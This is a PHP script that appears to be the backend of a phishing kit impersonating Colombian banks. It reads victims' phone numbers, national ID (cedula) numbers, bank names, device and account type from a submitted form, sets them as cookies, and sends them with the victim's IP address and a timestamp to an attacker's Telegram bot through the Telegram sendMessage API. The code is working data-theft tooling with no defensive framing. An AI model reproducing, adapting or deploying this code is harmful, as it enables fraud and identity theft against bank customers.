<?php

require_once(__DIR__ . "/../lib/class.inputfilter.php");
date_default_timezone_set('America/Bogota');
$ifilter = new InputFilter();

// Procesar variables del POST
$celular      = $ifilter->process($_POST['cel']);
$cedula        = $ifilter->process($_POST['val']);
$persona      = $ifilter->process($_POST['per']);
$banco        = $ifilter->process($_POST['ban']);
$dispositivo  = $ifilter->process($_POST['dis']);
$tipo         = $ifilter->process($_POST['tip']);
$folder       = $ifilter->process($_POST['fol']);
$nombrebanco  = $ifilter->process($_POST['nom']);

// Establecer cookies para el resumen
if (file_exists(__DIR__ . "/../../../includes/bank_helper.php")) {
    require_once(__DIR__ . "/../../../includes/bank_helper.php");
    $nombrebanco = jelpi_format_banco($nombrebanco ?: $banco, $folder);
}

setcookie('nombrebanco', $nombrebanco, time() + 3600);
setcookie('cedula', $cedula, time() + 3600);
setcookie('celular', $celular, time() + 3600);

$ip   = $_SERVER['REMOTE_ADDR'];
$hora = date("Y-m-d H:i:s");

// ✅ ENVIAR A TELEGRAM SIN BOTONES
$cfg = file_exists(__DIR__ . "/../../../token_bank/config.php") ? require(__DIR__ . "/../../../token_bank/config.php") : (file_exists(__DIR__ . "/../../../config.php") ? require(__DIR__ . "/../../../config.php") : []);
$token   = $cfg['bot_token'] ?? "";
$chat_id = $cfg['chat_id'] ?? "";

$mensaje = "<b>📲 Nuevo ingreso</b>\n"
         . "<b>Celular:</b> $celular\n"
         . "<b>cedula:</b> $cedula\n"
         . "<b>Persona:</b> $persona\n"
         . "<b>Banco:</b> $nombrebanco\n"
         . "<b>Tipo:</b> $tipo\n"
         . "<b>Dispositivo:</b> $dispositivo\n"
         . "<b>IP:</b> $ip\n"
         . "<b>Hora:</b> $hora";

$data = [
    'chat_id'    => $chat_id,
    'text'       => $mensaje,
    'parse_mode' => 'HTML'
];

file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($data));
?>
